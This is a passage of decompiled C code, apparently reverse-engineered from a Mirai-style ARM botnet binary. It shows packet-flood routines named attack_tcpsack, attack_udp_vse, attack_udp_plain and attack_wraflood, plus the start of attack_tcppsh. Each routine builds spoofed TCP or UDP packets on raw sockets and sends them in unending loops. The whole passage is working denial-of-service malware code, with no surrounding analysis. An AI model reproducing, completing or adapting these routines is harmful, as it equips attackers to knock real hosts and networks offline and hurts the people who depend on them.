      uVar8 = rand_next();
      uVar8 = (uVar8 >> param_2[1].sa_data[2]) +
              (uVar9 << 0x18 | (uVar9 >> 8 & 0xff) << 0x10 | (uVar9 >> 0x10 & 0xff) << 8 |
              uVar9 >> 0x18);
      *(uint *)(param_2->sa_data + 2) =
           uVar8 * 0x1000000 | (uVar8 >> 8 & 0xff) << 0x10 | (uVar8 >> 0x10 & 0xff) << 8 |
           uVar8 >> 0x18;
    }
    iVar11 = iVar11 + 1;
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_tcpsack @ 00011eec ----

void attack_tcpsack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  void *pvVar14;
  uint uVar15;
  int iVar16;
  int __fd;
  int iVar17;
  uint uVar18;
  undefined4 uVar19;
  undefined1 *puVar20;
  undefined4 uVar21;
  uint uVar22;
  sockaddr *__addr;
  void *__buf;
  int iVar23;
  char local_60;
  int local_2c [2];
  
  iVar23 = DAT_00012214 + 0x11efe;
  pvVar14 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar4 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar23 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar23 + DAT_00012218));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar17 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar17 != -1) {
      for (local_2c[0] = 0; local_2c[0] < (int)param_1; local_2c[0] = local_2c[0] + 1) {
        rand();
        iVar17 = local_2c[0];
        puVar20 = (undefined1 *)calloc(0xffff,1);
        puVar20[1] = uVar1;
        puVar20[8] = uVar2;
        *(undefined1 **)((int)pvVar14 + iVar17 * 4) = puVar20;
        *puVar20 = 0x45;
        *(undefined2 *)(puVar20 + 2) = 0x3c00;
        *(ushort *)(puVar20 + 4) = uVar4 << 8 | uVar4 >> 8;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar20 + 6) = 0x40;
        }
        puVar20[9] = 6;
        *(int *)(puVar20 + 0xc) = iVar23;
        *(undefined4 *)(puVar20 + 0x10) = *(undefined4 *)(iVar17 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar20 + 0x14) = uVar5 << 8 | uVar5 >> 8;
        *(ushort *)(puVar20 + 0x16) = uVar6 << 8 | uVar6 >> 8;
        *(uint *)(puVar20 + 0x18) = (uVar15 & 0xff) << 8 | uVar15 >> 8 & 0xff;
        *(ushort *)(puVar20 + 0x20) =
             (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 | (uVar9 & 1) << 0xb
             | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd | *(ushort *)(puVar20 + 0x20) & 0xc00f;
        *(undefined2 *)(puVar20 + 0x28) = 0x402;
        uVar18 = rand_next();
        uVar18 = (uVar18 & 0xf) + 0x578;
        *(undefined4 *)(puVar20 + 0x2c) = DAT_0001220c;
        *(ushort *)(puVar20 + 0x2a) = (ushort)((uVar18 & 0xff) << 8) | (ushort)(uVar18 >> 8);
        uVar21 = rand_next();
        uVar19 = DAT_00012210;
        *(undefined4 *)(puVar20 + 0x34) = 0;
        *(undefined4 *)(puVar20 + 0x38) = uVar19;
        *(undefined4 *)(puVar20 + 0x30) = uVar21;
      }
      local_60 = (char)uVar7;
      do {
        for (local_2c[0] = 0; local_2c[0] < (int)param_1; local_2c[0] = local_2c[0] + 1) {
          __buf = *(void **)((int)pvVar14 + local_2c[0] * 4);
          iVar17 = local_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar17 + 0x14) < 0x20) {
            uVar22 = *(uint *)(iVar17 + 0x10);
            uVar18 = rand_next();
            uVar18 = (uVar18 >> (uint)*(byte *)(local_2c[0] * 0x18 + param_2 + 0x14)) +
                     (uVar22 << 0x18 | (uVar22 >> 8 & 0xff) << 0x10 | (uVar22 >> 0x10 & 0xff) << 8 |
                     uVar22 >> 0x18);
            *(uint *)((int)__buf + 0x10) =
                 uVar18 * 0x1000000 | (uVar18 >> 8 & 0xff) << 0x10 | (uVar18 >> 0x10 & 0xff) << 8 |
                 uVar18 >> 0x18;
          }
          if (iVar23 == -1) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar19;
          }
          if (uVar4 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar13;
          }
          if (uVar5 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar13;
          }
          if (uVar6 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar13;
          }
          if (uVar15 == 0xffff) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar19;
          }
          if (iVar16 == 0xffff) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar19;
          }
          if (local_60 != '\0') {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar13;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar13 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar13;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar13 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar13;
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_vse @ 0001221c ----

void attack_udp_vse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  undefined2 uVar7;
  void *pvVar8;
  undefined4 uVar9;
  int __fd;
  int iVar10;
  uint uVar11;
  undefined1 *puVar12;
  int iVar13;
  uint uVar14;
  sockaddr *__addr;
  void *__buf;
  undefined4 *puVar15;
  int local_30;
  uint local_2c [2];
  
  iVar13 = DAT_00012440 + 0x12230;
  pvVar8 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar4 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,7,0x6987);
  table_unlock_val(2);
  uVar9 = table_retrieve_val(2,local_2c);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_30 = 1;
    iVar10 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar10 != -1) {
      iVar10 = 0;
      while (iVar10 < (int)param_1) {
        local_30 = iVar10;
        puVar12 = (undefined1 *)calloc(0x80,1);
        puVar12[1] = uVar1;
        *(undefined1 **)((int)pvVar8 + iVar10 * 4) = puVar12;
        *puVar12 = 0x45;
        puVar12[8] = uVar2;
        uVar11 = (local_2c[0] & 0xffff) + 0x20;
        *(ushort *)(puVar12 + 2) = (ushort)((uVar11 & 0xff) << 8) | (ushort)(uVar11 >> 8) & 0xff;
        *(ushort *)(puVar12 + 4) = uVar4 << 8 | uVar4 >> 8;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar12 + 6) = 0x40;
        }
        puVar12[9] = 0x11;
        uVar11 = (local_2c[0] & 0xffff) + 0xc;
        puVar15 = *(undefined4 **)(iVar13 + DAT_00012444);
        *(ushort *)(puVar12 + 0x18) = (ushort)((uVar11 & 0xff) << 8) | (ushort)(uVar11 >> 8) & 0xff;
        *(undefined4 *)(puVar12 + 0xc) = *puVar15;
        *(undefined4 *)(puVar12 + 0x10) = *(undefined4 *)(iVar10 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar12 + 0x14) = uVar5 << 8 | uVar5 >> 8;
        *(ushort *)(puVar12 + 0x16) = uVar6 << 8 | uVar6 >> 8;
        *(undefined4 *)(puVar12 + 0x1c) = 0xffffffff;
        util_memcpy(puVar12 + 0x20,uVar9);
        iVar10 = local_30 + 1;
      }
      do {
        for (local_30 = 0; local_30 < (int)param_1; local_30 = local_30 + 1) {
          __buf = *(void **)((int)pvVar8 + local_30 * 4);
          iVar13 = local_30 * 0x18 + param_2;
          if (*(byte *)(iVar13 + 0x14) < 0x20) {
            uVar14 = *(uint *)(iVar13 + 0x10);
            uVar11 = rand_next();
            uVar11 = (uVar11 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14)) +
                     (uVar14 << 0x18 | (uVar14 >> 8 & 0xff) << 0x10 | (uVar14 >> 0x10 & 0xff) << 8 |
                     uVar14 >> 0x18);
            *(uint *)((int)__buf + 0x10) =
                 uVar11 * 0x1000000 | (uVar11 >> 8 & 0xff) << 0x10 | (uVar11 >> 0x10 & 0xff) << 8 |
                 uVar11 >> 0x18;
          }
          if (uVar4 == 0xffff) {
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar7;
          }
          if (uVar5 == 0xffff) {
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar7;
          }
          if (uVar6 == 0xffff) {
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar7;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar7 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar7;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar7 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_2c[0] + 0xc);
          *(undefined2 *)((int)__buf + 0x1a) = uVar7;
          __addr = (sockaddr *)(local_30 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_2c[0] + 0x20,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_plain @ 00012448 ----

void attack_udp_plain(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  ushort uVar3;
  ushort uVar4;
  void *pvVar5;
  void *pvVar6;
  uint uVar7;
  int __fd;
  uint uVar8;
  uint uVar9;
  size_t sVar10;
  int iVar11;
  void *pvVar12;
  sockaddr local_38;
  
  pvVar5 = calloc(param_1,4);
  pvVar6 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,0,0x1000);
  cVar1 = attack_get_opt_int(param_3,param_4,1);
  memset(&local_38,0,0x10);
  if (uVar3 == 0xffff) {
    uVar3 = rand_next();
  }
  else {
    uVar3 = uVar3 << 8 | uVar3 >> 8;
  }
  iVar11 = 0;
  while( true ) {
    if ((int)param_1 <= iVar11) {
      do {
        for (sVar10 = 0; param_1 != sVar10; sVar10 = sVar10 + 1) {
          pvVar12 = *(void **)((int)pvVar5 + sVar10 * 4);
          if (cVar1 != '\0') {
            rand_str(pvVar12,uVar7 & 0xffff);
          }
          send(*(int *)((int)pvVar6 + sVar10 * 4),pvVar12,uVar7 & 0xffff,0x4000);
        }
      } while( true );
    }
    pvVar12 = calloc(0xffff,1);
    *(void **)((int)pvVar5 + iVar11 * 4) = pvVar12;
    uVar4 = uVar2 << 8 | uVar2 >> 8;
    if (uVar2 == 0xffff) {
      uVar4 = rand_next();
    }
    *(ushort *)param_2->sa_data = uVar4;
    __fd = socket(2,2,0x11);
    *(int *)((int)pvVar6 + iVar11 * 4) = __fd;
    if (__fd == -1) break;
    local_38.sa_family = 2;
    local_38.sa_data[2] = '\0';
    local_38.sa_data[3] = '\0';
    local_38.sa_data[4] = '\0';
    local_38.sa_data[5] = '\0';
    local_38.sa_data._0_2_ = uVar3;
    bind(__fd,&local_38,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar9._0_2_ = param_2[1].sa_family;
      uVar9._2_1_ = param_2[1].sa_data[0];
      uVar9._3_1_ = param_2[1].sa_data[1];
      uVar8 = rand_next();
      uVar8 = (uVar8 >> param_2[1].sa_data[2]) +
              (uVar9 << 0x18 | (uVar9 >> 8 & 0xff) << 0x10 | (uVar9 >> 0x10 & 0xff) << 8 |
              uVar9 >> 0x18);
      *(uint *)(param_2->sa_data + 2) =
           uVar8 * 0x1000000 | (uVar8 >> 8 & 0xff) << 0x10 | (uVar8 >> 0x10 & 0xff) << 8 |
           uVar8 >> 0x18;
    }
    iVar11 = iVar11 + 1;
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_wraflood @ 00012588 ----

void attack_wraflood(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  void *pvVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  int __fd;
  int iVar18;
  uint uVar19;
  undefined4 uVar20;
  undefined1 *puVar21;
  char extraout_r1;
  char extraout_r1_00;
  char extraout_r1_01;
  char extraout_r1_02;
  char extraout_r1_03;
  int extraout_r1_04;
  undefined4 uVar22;
  int extraout_r1_05;
  int extraout_r1_06;
  undefined4 *puVar23;
  int iVar24;
  uint uVar25;
  sockaddr *__addr;
  undefined4 *puVar26;
  void *__buf;
  undefined4 *puVar27;
  int iVar28;
  int local_98;
  undefined4 local_94;
  undefined4 uStack_90;
  undefined4 uStack_8c;
  undefined4 local_88;
  undefined4 local_84;
  undefined4 uStack_80;
  undefined4 local_78 [4];
  undefined4 local_68;
  undefined4 uStack_64;
  undefined4 uStack_60;
  undefined4 uStack_5c;
  undefined4 local_58;
  uint local_54 [4];
  undefined4 local_44;
  undefined4 uStack_40;
  undefined4 uStack_3c;
  undefined4 uStack_38;
  undefined4 local_34;
  undefined4 uStack_30;
  undefined4 uStack_2c;
  
  iVar28 = DAT_000129c0 + 0x1259a;
  rand_init();
  pvVar14 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar11 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  attack_get_opt_int(param_3,param_4,1,0);
  iVar28 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar28 + DAT_000129c4));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_98 = 1;
    iVar18 = setsockopt(__fd,0,3,&local_98,4);
    iVar1 = DAT_000129cc;
    iVar24 = DAT_000129c8;
    if (iVar18 != -1) {
      uVar15 = uVar15 & 0xff;
      puVar27 = (undefined4 *)(DAT_000129c8 + 0x1279a);
      iVar18 = 0;
      while (iVar18 < (int)param_1) {
        local_98 = iVar18;
        puVar21 = (undefined1 *)calloc(0x5e6,1);
        *(undefined1 **)((int)pvVar14 + iVar18 * 4) = puVar21;
        *puVar21 = 0x45;
        puVar21[1] = uVar2;
        *(undefined2 *)(puVar21 + 2) = 0x4000;
        *(ushort *)(puVar21 + 4) = uVar10 << 8 | uVar10 >> 8;
        *(undefined2 *)(puVar21 + 6) = 0x40;
        if (uVar15 == 0) {
          uVar20 = rand_next();
          __aeabi_uidivmod(uVar20,0x1f);
          uVar15 = extraout_r1_04 + 100U & 0xff;
        }
        puVar21[8] = (char)uVar15;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar21 + 6) = 0x40;
        }
        puVar21[9] = 6;
        *(int *)(puVar21 + 0xc) = iVar28;
        *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(local_98 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar21 + 0x14) = uVar11 << 8 | uVar11 >> 8;
        *(ushort *)(puVar21 + 0x16) = uVar12 << 8 | uVar12 >> 8;
        *(uint *)(puVar21 + 0x18) = (uVar16 & 0xff) << 8 | uVar16 >> 8 & 0xff;
        puVar21[0x21] =
             bVar9 & 1 | (bVar8 & 1) << 1 | (bVar7 & 1) << 2 | (bVar6 & 1) << 3 | (bVar5 & 1) << 4 |
             (bVar4 & 1) << 5 | puVar21[0x21] & 0xc0;
        local_54[0] = *(uint *)(iVar24 + 0x12756);
        local_54[1] = *(undefined4 *)(iVar24 + 0x1275a);
        local_54[2] = *(undefined4 *)(iVar24 + 0x1275e);
        local_54[3] = *(undefined4 *)(iVar24 + 0x12762);
        local_44 = *(undefined4 *)(iVar24 + 0x12766);
        uStack_40 = *(undefined4 *)(iVar24 + 0x1276a);
        uStack_3c = *(undefined4 *)(iVar24 + 0x1276e);
        uStack_38 = *(undefined4 *)(iVar24 + 0x12772);
        puVar26 = (undefined4 *)(iVar24 + 0x12782);
        local_34 = *(undefined4 *)(iVar24 + 0x12776);
        uStack_30 = *(undefined4 *)(iVar24 + 0x1277a);
        uStack_2c = *(undefined4 *)(iVar24 + 0x1277e);
        puVar23 = &local_94;
        do {
          uVar20 = *puVar26;
          uVar22 = puVar26[1];
          puVar26 = puVar26 + 2;
          *puVar23 = uVar20;
          puVar23[1] = uVar22;
          puVar23 = puVar23 + 2;
        } while (puVar26 != puVar27);
        *(undefined1 *)puVar23 = *(undefined1 *)puVar27;
        local_78[0] = *(undefined4 *)(iVar1 + 0x127b6);
        local_78[1] = *(undefined4 *)(iVar1 + 0x127ba);
        local_78[2] = *(undefined4 *)(iVar1 + 0x127be);
        local_78[3] = *(undefined4 *)(iVar1 + 0x127c2);
        local_68 = *(undefined4 *)(iVar1 + 0x127c6);
        uStack_64 = *(undefined4 *)(iVar1 + 0x127ca);
        uStack_60 = *(undefined4 *)(iVar1 + 0x127ce);
        uStack_5c = *(undefined4 *)(iVar1 + 0x127d2);
        local_58 = *(undefined4 *)(iVar1 + 0x127d6);
        uVar20 = rand_next();
        __aeabi_uidivmod(uVar20,9);
        local_94 = CONCAT13((char)local_78[extraout_r1_05],(undefined3)local_94);
        uVar20 = rand_next();
        __aeabi_uidivmod(uVar20,6);
        uStack_90 = CONCAT13(extraout_r1 + '\x06',(undefined3)uStack_90);
        uVar20 = rand_next();
        __aeabi_uidivmod(uVar20,0xfa);
        local_88 = CONCAT31(local_88._1_3_,extraout_r1_00 + '\x01');
        uVar20 = rand_next();
        __aeabi_uidivmod(uVar20,0xfa);
        local_88._0_2_ = CONCAT11(extraout_r1_01 + '\x01',(undefined1)local_88);
        uVar20 = rand_next();
        __aeabi_uidivmod(uVar20,0xfa);
        local_88._0_3_ = CONCAT12(extraout_r1_02 + '\x01',(undefined2)local_88);
        uVar20 = rand_next();
        __aeabi_uidivmod(uVar20,0xfa);
        local_88 = CONCAT13(extraout_r1_03 + '\x01',(undefined3)local_88);
        uVar20 = rand_next();
        __aeabi_uidivmod(uVar20,0xb);
        *(ushort *)(puVar21 + 0x22) =
             (ushort)((local_54[extraout_r1_06] & 0xff) << 8) |
             (ushort)(local_54[extraout_r1_06] >> 8) & 0xff;
        *(undefined4 *)(puVar21 + 0x28) = local_94;
        *(undefined4 *)(puVar21 + 0x2c) = uStack_90;
        *(undefined4 *)(puVar21 + 0x30) = uStack_8c;
        *(undefined4 *)(puVar21 + 0x34) = local_88;
        *(undefined4 *)(puVar21 + 0x38) = local_84;
        *(undefined4 *)(puVar21 + 0x3c) = uStack_80;
        puVar21[0x20] = puVar21[0x20] & 0xf | 0xb0;
        iVar18 = local_98 + 1;
      }
      do {
        for (local_98 = 0; local_98 < (int)param_1; local_98 = local_98 + 1) {
          __buf = *(void **)((int)pvVar14 + local_98 * 4);
          iVar24 = local_98 * 0x18 + param_2;
          if (*(byte *)(iVar24 + 0x14) < 0x20) {
            uVar25 = *(uint *)(iVar24 + 0x10);
            uVar15 = rand_next();
            uVar15 = (uVar15 >> (uint)*(byte *)(local_98 * 0x18 + param_2 + 0x14)) +
                     (uVar25 << 0x18 | (uVar25 >> 8 & 0xff) << 0x10 | (uVar25 >> 0x10 & 0xff) << 8 |
                     uVar25 >> 0x18);
            *(uint *)((int)__buf + 0x10) =
                 uVar15 * 0x1000000 | (uVar15 >> 8 & 0xff) << 0x10 | (uVar15 >> 0x10 & 0xff) << 8 |
                 uVar15 >> 0x18;
          }
          if (iVar28 == -1) {
            uVar15 = rand_next();
            uVar25 = rand_next();
            uVar19 = rand_next();
            bVar4 = rand_next();
            *(uint *)((int)__buf + 0xc) =
                 (uint)bVar4 | uVar19 & 0xff00 | uVar15 & 0xff000000 | uVar25 & 0xff0000;
          }
          if (uVar10 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar13;
          }
          if (uVar11 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar13;
          }
          if (uVar12 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar13;
          }
          if (uVar16 == 0xffff) {
            uVar20 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar20;
          }
          if (iVar17 == 0xffff) {
            uVar20 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar20;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar13 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar13;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar13 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2c00,0x2c);
          *(undefined2 *)((int)__buf + 0x24) = uVar13;
          __addr = (sockaddr *)(local_98 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x40,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcppsh @ 000129d0 ----

void attack_tcppsh(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  void *pvVar15;
  uint uVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int __fd;
  int iVar20;
  uint uVar21;
  undefined4 uVar22;
  undefined1 *puVar23;
  long lVar24;
  undefined2 extraout_r1;
  uint uVar25;
  sockaddr *__addr;
  void *__buf;
  uint uVar26;
  int local_2c [2];
  
  iVar19 = DAT_00012cf8;
  pvVar15 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,1);
  uVar11 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  cVar4 = attack_get_opt_int(param_3,param_4,1);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar19 + 0x129f6 + DAT_00012cfc)
                            );
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar20 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar20 != -1) {
      iVar20 = 0;
      while (iVar20 < (int)param_1) {
        local_2c[0] = iVar20;
        puVar23 = (undefined1 *)calloc(0x5b2,1);
        puVar23[1] = uVar1;
        puVar23[8] = uVar2;
        *(undefined1 **)((int)pvVar15 + iVar20 * 4) = puVar23;
        *puVar23 = 0x45;
        *(ushort *)(puVar23 + 2) =
             (ushort)((iVar18 + 0x28U & 0xff) << 8) | (ushort)(iVar18 + 0x28U >> 8) & 0xff;
        *(ushort *)(puVar23 + 4) = uVar5 << 8 | uVar5 >> 8;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar23 + 6) = 0x40;
        }
        puVar23[9] = 6;
        *(int *)(puVar23 + 0xc) = iVar19;
        *(undefined4 *)(puVar23 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar23 + 0x14) = uVar6 << 8 | uVar6 >> 8;
        *(ushort *)(puVar23 + 0x16) = uVar7 << 8 | uVar7 >> 8;
        *(uint *)(puVar23 + 0x18) = (uVar16 & 0xff) << 8 | uVar16 >> 8 & 0xff;
        *(ushort *)(puVar23 + 0x20) =
             (uVar13 & 1) << 8 | 0xa0 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd | *(ushort *)(puVar23 + 0x20) & 0xc00f;
        lVar24 = rand();
        __aeabi_idivmod(lVar24,0xffff);
        *(undefined2 *)(puVar23 + 0x22) = extraout_r1;
        iVar20 = local_2c[0] + 1;
      }
      uVar26 = iVar18 + 0x14;
      do {
        for (local_2c[0] = 0; local_2c[0] < (int)param_1; local_2c[0] = local_2c[0] + 1) {
          __buf = *(void **)((int)pvVar15 + local_2c[0] * 4);
          iVar20 = local_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar20 + 0x14) < 0x20) {
            uVar25 = *(uint *)(iVar20 + 0x10);
            uVar21 = rand_next();
            uVar21 = (uVar21 >> (uint)*(byte *)(local_2c[0] * 0x18 + param_2 + 0x14)) +
                     (uVar25 << 0x18 | (uVar25 >> 8 & 0xff) << 0x10 | (uVar25 >> 0x10 & 0xff) << 8 |
                     uVar25 >> 0x18);
            *(uint *)((int)__buf + 0x10) =
                 uVar21 * 0x1000000 | (uVar21 >> 8 & 0xff) << 0x10 | (uVar21 >> 0x10 & 0xff) << 8 |
                 uVar21 >> 0x18;
          }
          if (iVar19 == -1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar22;
          }
          if (uVar5 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar14;
          }
          if (uVar6 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar14;
          }
          if (uVar7 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar14;
          }
          if (uVar16 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar22;
          }
          if (iVar17 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar22;
          }
          if (cVar4 != '\0') {
            rand_str((int)__buf + 0x28,iVar18);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar14 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar14;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar14 = checksum_tcpudp(__buf,(int)__buf + 0x14,(uVar26 & 0xff) << 8 | uVar26 >> 8 & 0xff
                                   ,uVar26);
          *(undefined2 *)((int)__buf + 0x24) = uVar14;
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
